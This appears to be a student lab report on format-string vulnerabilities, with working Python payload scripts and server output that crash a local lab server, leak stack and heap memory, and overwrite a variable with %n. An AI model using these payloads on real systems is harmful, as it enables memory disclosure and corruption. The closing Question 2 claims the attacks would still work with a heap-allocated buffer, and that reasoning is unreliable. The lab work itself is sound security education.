# Lab Report 6

This week's objective is to explore and understand format-string vulnerabilities.

## Question 1: Tasks 1-3 Implementation

### Task 1: Crashing the Program

**Objective:** Crash the server program using an input payload.

In this task we need to produce an input that makes the program invoked by the server crash while it is executing `myprintf()`. We can verify the crash by observing the server container console - if it returns normally we should see `"Returned properly"` and simley faces, otherwise, it implies the child process crashed.

Preparation:

1. Start the containers.

```
docker-compose up
```

2. Confirm the target IP and port: 10.0.0.5:9090

3. Send a simple message and record server console output to capture addresses and baseline behavior.

```
echo hello | nc 10.9.0.5 9090
```

Executing the command above produces the server terminal output shown in the image below. The server prints the input buffer address, the secret string address, the target variable address, and confirms normal execution when `myprintf()` returns.

![first request to container server](./docs/images/logbook6/docker_print.png)

**After that we can start to explore a way to crash the server program.**

Procedure

`printf(msg)` is used unsafely in the program. When `printf` interprets format specifiers it consumes values from the stack as arguments
The simplest way to cause a crash is to force printf to use `%s` repeatedly until it pulls an invalid pointer from the stack and deferences it.

**Note:** `%s` - Takes an argument and prints it as a string

1. Create a python script that will create a file with the payload that will be sent to the server.

Based on the `build_string.py` program in the attack-code we created a python script that builds an input to crash the `myprintf` call by repeating %s many times.

**crash_payload.py:**
![crash payload script](./docs/images/logbook6/crash_payload_script.png)

- Allocates a 1500-byte content buffer initialized with zeros.
- Builds a format string composed of 400 occurences of `%s` (separated by spaces).
- Encodes the string with Latin-1 and places it at offset 0 of the buffer.
- Writes the buffer to `badfile`.

2. Change the permissions of the script so we can execute it

```
chmod +x crash_payload.py
```

3. Send the payload to the server.

We first sent the benign message so we could see what it should be printed (the correct output from the server).

![crash payloads sent](./docs/images/logbook6/crash_payloads_sent.png)

4. Check the server output

![server crash output](./docs/images/logbook6/server_output_crash.png)

In the benign run, `myprintf()` prints the input, returns normally, and the server prints `"Returned properly"`.
In the attack run, the child process executing `myprintf` does not reach the post-call prints. The missing `"Returned properly"` indicates the child likely crashed, stopping on:

```
server-10.9.0.5 | The target variable's value (before): 0x11223344
```

So, we can infer that the program crashed successfully because the confirmation message was not sent.

### Task 2: Printing Out The Server Program’s Memory

**Objective:** Get the server to print out some data from its memory (Stack and Heap).

#### Task 2.A: Stack Data


**Objective:** Leak stack data by exploiting the format string vulnerability with `%x` to determine the position of our input in the stack frame.

The image below represents the stack of the program `format.c` that contains the format string vulnerability inside `myprintf` function. This image is very important to understand how the stack works and how we can exploit the vulnerability by using the `%x` format specifier to get data from the stack.

![program stack](./docs/images/logbook6/program_stack.png)

**Approach:**


To determine how many `%x` format specifiers are needed to print the first four bytes of our input, we insert a unique 4-byte marker at the start of the payload. By incrementally increasing the number of `%x` specifiers, we can observe when our marker appears in the output, revealing its position in the stack as interpreted by `printf`.

The following Python script generates a series of payload files to be sent to the server for this purpose:

`print_stack.py`

```py
#!/usr/bin/env python3
from struct import pack
import os

os.makedirs("stack", exist_ok=True)

# Unique marker (little-endian)
marker = pack("<I", 0xcafebabe)  # b'\xbe\xba\xfe\xca'

# Try different numbers of %x
for i in range(0, 100):
    payload = marker + b"|%x" * i
    payload += b"\n";
    with open(f"stack/payload_{i}.bin", "wb") as f:
        f.write(payload)
    print(f"Generated payload_{i}.bin with {i} %x specifiers")
```

```sh
[11/08/25]seed@VM:~/.../attack-code$ python3 print_stack.py
Generated payload_5.bin with 5 %x specifiers
Generated payload_6.bin with 6 %x specifiers
Generated payload_7.bin with 7 %x specifiers
Generated payload_8.bin with 8 %x specifiers
Generated payload_9.bin with 9 %x specifiers
Generated payload_10.bin with 10 %x specifiers
[...]
```

![print_stack_fail](./docs/images/logbook6/print_stack_fail.jpg)


![print_stack_success](./docs/images/logbook6/print_stack_success.jpg)

Running this script generates payloads with increasing numbers of `%x` specifiers. By sending these to the vulnerable server and examining the output, we find that with 64 `%x` specifiers, the unique marker (`0xcafebabe`) appears in the output. This means our input occupies the 64th argument position in `printf`'s stack frame.

This is confirmed by the payload length calculation: $4 + 3 \times 64 + 1 = 197$ bytes, matching the server's reported input size. Thus, the 64th `%x` prints our marker, confirming the correct offset.

We also created a script called `find_offset.py` that automatically discovers the format-string offset by sending payloads with increasing numbers of %x specifiers to the server and checking container logs for the 0xcafebabe marker. It repeats this process until the marker appears, revealing the correct argument position in printf's stack.


`find_offset.py`

``` py
#!/usr/bin/env python3
import subprocess
import time


def get_container_id_by_ip(target_ip="10.9.0.5"):
    try:
        # Get running containers, filter by IP in name
        result = subprocess.run(
            ["docker", "ps", "--format", "{{.ID}} {{.Names}}"],
            capture_output=True, text=True, check=True
        )
        for line in result.stdout.strip().splitlines():
            if not line.strip():
                continue
            cid, name = line.split(maxsplit=1)
            if target_ip in name:
                return cid
    except Exception as e:
        print(f"[!] Failed to find container for {target_ip}: {e}")
    return None


# Configuration
MARKER = 0xcafebabe
MARKER_BYTES = MARKER.to_bytes(4, 'little')  # b'\xbe\xba\xfe\xca'
IP, PORT = "10.9.0.5", "9090"
CONTAINER = get_container_id_by_ip(target_ip="10.9.0.5")
SEARCH_RANGE = range(1, 100)  # 1 to 100 inclusive

print("[+] Format String Offset Finder (Linear Search)")
print(f"[-] Target: {IP}:{PORT}")
print(f"[-] Container: {CONTAINER}")
print(f"[-] Marker: 0x{MARKER:08x} → bytes {MARKER_BYTES}")
print()

found = None
for step, n in enumerate(SEARCH_RANGE, 1):
    #payload = MARKER_BYTES + f"%{n}$x\n".encode("latin-1")
    payload = MARKER_BYTES + (b"|%x" * n) + b"\n"
    print(f"[{step}] Trying N = {n} → payload with {n} %x specifiers")

    # Send payload
    subprocess.run(["timeout", "1", "nc", IP, PORT],
                   input=payload, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

    time.sleep(0.3)  # Let server process & log

    # Check logs
    try:
        logs = subprocess.run(["docker", "logs", CONTAINER],
                              capture_output=True, text=True, check=True).stdout
        if "cafebabe" in logs.lower():
            found = n
            print(f"FOUND! Marker at N = {n}")
            break
    except Exception:
        pass

print()
if found is not None:
    print(f"Result: Your input starts at argument position {found}")

else:
    print("Marker not found.")
```

![find_offset_start](./docs/images/logbook6/find_offset_1.png)
![find_offset_end](./docs/images/logbook6/find_offset_2.png)
![find_offset_server](./docs/images/logbook6/find_offset_server.png)




#### Task 2.B: Heap Data

**Objective:** Print out a secret message stored in the heap by leveraging the format string vulnerability to read arbitrary memory.

**Approach:**

To print the secret message, we first obtain its address from the server's output. We then craft a payload that places this address (in binary form) at the start of our input, followed by a format string that instructs `printf` to treat the 64th argument as a pointer to a string and print it. This relies on our prior discovery (from Task 2.A) that our input appears as the 64th argument in the stack frame.

The following Python script generates the payload file to be sent to the server:

`get_secret_message.py`

```py
#!/usr/bin/env python3

from struct import pack
import os

os.makedirs("heap", exist_ok=True)

# The secret message's address
secret_addr = pack("<I", 0x080b4008) # b'\x08\x40\x0b\x08'

# Use direct access: %64$s
payload = secret_addr + b'%64$s'

with open('heap/get_secret_payload.bin', 'wb') as f:
    f.write(payload)

print("Generated get_secret_payload.bin.")
```

```sh
[11/08/25]seed@VM:~/.../attack-code$ python3 get_secret_message.py
Generated get_secret_payload.bin.
```

![get_secret_message_success](./docs/images/logbook6/get_secret_message_success.jpg)

The server output shows:

```
[...]
server-10.9.0.5 | The target variable's value (before): 0x11223344
server-10.9.0.5 |@
                 A secret message
server-10.9.0.5 | The target variable's value (after):  0x11223344
server-10.9.0.5 | (^_^)(^_^)  Returned properly (^_^)(^_^)
```

This confirms that the exploit was successful: the secret message stored in the heap was printed by the server, as shown by the line containing "A secret message", and the program returned normally. This demonstrates that we were able to read arbitrary memory from the server process using the format string vulnerability and the `%64$s` specifier.

**Justification: Why `%64$s` Works and Is Necessary**

The `%64$s` format specifier is a POSIX extension that allows us to directly access the 64th argument passed to `printf`, treating it as a pointer to a string. Although only one argument (`msg`) is explicitly passed to `printf`, the function interprets the stack as if many arguments are present, based on the format string. From Task 2.A, we know that the first 4 bytes of our input appear as the 64th argument. By crafting a payload like:

```c
printf("\x08\x40\x0b\x08%64$s");
```

- `printf` sees `%64$s` and fetches the 64th stack value, which is our provided address (e.g., `0x080b4008`).
- It dereferences this as a string pointer and prints the string at that address (e.g., `"A secret message\n"`).

This technique allows us to read arbitrary memory from the server by supplying the desired address at the correct stack position. It is only possible because we previously determined the correct argument offset.

---

**Why Not Just Use `%s`?**

If we simply used:
```py
payload = addr_bytes + b'%s'
```
then `printf` would interpret the first argument after the format string (which is not our address) as a pointer, likely resulting in a crash or garbage output.

The key insight is that we must first determine which argument position on the stack contains our provided 4-byte input. This is crucial: without knowing the correct offset (found in Task 2.A), we cannot use direct parameter access (`%64$s`) to reliably read memory. We also cannot just try to print many `%s` specifiers in hopes of hitting our input—doing so would almost certainly crash the program, as most stack values are not valid pointers. Thus, identifying the exact argument position is essential for precise and safe exploitation of the vulnerability.



### Task 3: Modifying the Server Program’s Memory

#### Task 3.A: Changing the Value of a Target Variable

**Objective:**
Demonstrate the ability to modify the value of a specific variable (`target`) in the server program’s memory using a format string vulnerability. The original value of `target` is `0x11223344`. Success is achieved if the value is changed to anything else, regardless of the new value.

**Approach:**
First, we obtain the address of the `target` variable from the server’s printout. We then craft a payload that places this address (in binary form) at the start of our input, followed by a format string that instructs `printf` to write to that address. The `%n` format specifier in `printf` writes the number of bytes printed so far into the memory location pointed to by the corresponding argument. By using `%64$n`, we ensure that the 64th argument (our address) is used as the destination for the write.

The following Python script generates the payload file to be sent to the server:

`change_target.py`

```py
#!/usr/bin/env python3
from struct import pack
import os

os.makedirs("heap", exist_ok=True)

# The address of the target variable
target_addr = pack("<I", 0x080e5068)  # b'\x08\x0e\x50\x68'

# Use direct access: %64$n
payload = target_addr + b'%64$n'

with open('heap/change_target_payload.bin', 'wb') as f:
    f.write(payload)

print("Generated change_target_payload.bin.")
```

```sh
[11/08/25]seed@VM:~/.../attack-code$ python3 change_target.py
Generated change_target_payload.bin.
```

![change_target_success](./docs/images/logbook6/change_target_success.jpg)

The server output shows:

```
[...]
server-10.9.0.5 | The target variable's value (before): 0x11223344
server-10.9.0.5 | The target variable's value (after):  0x00000004
server-10.9.0.5 | (^_^)(^_^)  Returned properly (^_^)(^_^)
```

This confirms that the exploit was successful: the value of `target` was changed from its original value to `0x00000004`. The reason it changed specifically to 4 is due to how the `%n` format specifier works. In our payload, only the 4 bytes of the address were printed before `%64$n` was processed, so `printf` wrote the number of bytes output so far (which is 4) into the memory location pointed to by our address. This demonstrates precise control over the value written, based on the length of the printed output up to the `%n` specifier.



#### Task 3.B: Change the value to 0x5000

**Objective:**
Set the `target` variable in the server to the exact value `0x5000` (20480 decimal) using a format string exploit.

**Approach:**
To write a specific value to `target` using the `%n` format specifier, the number of characters printed by `printf` before `%n` must equal the value you want to write. For `0x5000`, this means printing 20480 characters.

However, the server only accepts up to 1500 bytes of input, so simply padding the payload with thousands of filler bytes is not possible. Instead, we use a format string width specifier: `%20476x`. This tells `printf` to print enough spaces so that, together with the 4 address bytes, the total output is 20480 characters. When `%64$n` is reached, `printf` writes 20480 to the address we control, setting `target` to `0x5000`.

**How the width specifier (`%<width>x`) works:**

The width specifier in a format string, such as `%20476x`, tells `printf` to print a total of 20476 characters for that specifier. If the number to be printed is shorter than the width, `printf` pads the output with spaces on the left. However, when used with `%x`, if there is no integer argument provided, `printf` will fetch a value from the stack and print it in hexadecimal, using the width to determine the total output length.

**Demonstration:**
```c
printf("hello%10x"); // Example output: hello  af95beb8
```
In this example:
- The string `hello` is printed first.
- `%10x` prints a value from the stack in hexadecimal, with the total width (including spaces and the hex value) being 10 characters. If the hexadecimal value is 8 characters long, the output will have 2 leading spaces followed by the 8-character hex value (e.g., `  af95beb8`).

In the context of the exploit, `%20476x` causes `printf` to print a large number of spaces (if the stack value is short), ensuring the total number of characters printed before `%n` is exactly what we need to control the value written to memory. This allows us to precisely set the value of the target variable, even with strict input size limits.

**Key Steps:**
1. Place the address of `target` (in little-endian) at the start of the payload.
2. Add `%20476x` to print the required number of spaces (20480 minus the 4 address bytes).
3. Add `%64$n` to write the total printed character count to the address (the 64th argument, which is our address).

The following Python script generates the payload file to be sent to the server:

`change_target_to.py`

```py
#!/usr/bin/env python3
from struct import pack
import os

os.makedirs("heap", exist_ok=True)

# The address of the target variable
target_addr = pack("<I", 0x080e5068)  # b'\x08\x0e\x50\x68'

num_target_addr_bytes = 4

# We want to print exactly 0x5000 = 20480 characters before %n
chars_needed = 0x5000  # 20480
chars_needed -= num_target_addr_bytes

# Format: address + "%20476x" + "%64$n"
payload = target_addr + f"%{chars_needed}x".encode('latin-1') + b"%64$n"

# Save payload
with open("heap/change_target_to_payload.bin", "wb") as f:
    f.write(payload)

print("Generated change_target_to_payload.bin (sets target = 0x5000)")
```

```sh
[11/08/25]seed@VM:~/.../attack-code$ python3 change_target_to.py
Generated change_target_to_payload.bin (sets target = 0x5000)
```

![change_target_to_success1](./docs/images/logbook6/change_target_to_success1.jpg)

![change_target_to_success2](./docs/images/logbook6/change_target_to_success2.jpg)


The server output shows:

```sh
server-10.9.0.5 | Received 16 bytes.
server-10.9.0.5 | Frame Pointer (inside myprintf):      0xffffcfa8
server-10.9.0.5 | The target variable's value (before): 0x11223344
server-10.9.0.5 | h
...lots of whitespace...

                   11223344The target variable's value (after):  0x00005000
server-10.9.0.5 | (^_^)(^_^)  Returned properly (^_^)(^_^)
```

This means the exploit worked as intended: the value of `target` was set to exactly `0x5000` by carefully controlling the number of characters printed before the `%n` specifier.

**Why this works:**
- The width specifier `%20476x` is essential: it allows us to print a large number of characters with a short payload, bypassing the input size limit.
- `%64$n` writes the total number of characters printed so far (20480) to the address we control, precisely setting `target` to `0x5000`.

**Summary:**
This technique is both efficient and necessary due to the server’s input limit. It demonstrates precise control over memory using format string vulnerabilities, even under strict input size constraints. It is a classic example of exploiting `%n` with width specifiers for arbitrary value writes.


## Question 2

The format string vulnerability (CWE-134) does not require the format string to be allocated on the stack, it arises whenever attacker-controlled input is passed as the format string to a function like `printf()`, regardless of whether that input resides on the stack, heap, or elsewhere. 

In our tasks, all exploits succeeded because we embedded addresses and format specifiers directly into the payload, and `printf()` interpreted the 64th stack argument (which contains the first 4 bytes of our input) as a pointer, not because the string itself was stored on the stack. If the input buffer were heap-allocated, the pointer to buf would still be passed on the stack, and the first 4 bytes of buf would occupy the same relative position in printf’s argument list, preserving the exploitability. Crucially, the addresses we injected (`0x080b4008`, `0x080e5068`) were embedded in the payload, and printf accessed them via direct parameter indexing (`%64$`), which depends only on argument position, not on where the format string lives. 

Therefore, none of the attacks performed in tasks 1 to 4 would fail if the format string were heap-allocated. The misconception that “the address must be on the stack” confuses the location of the format string with the location of arguments consumed by printf, only the latter matters, and it remains unchanged under heap allocation of the input buffer.
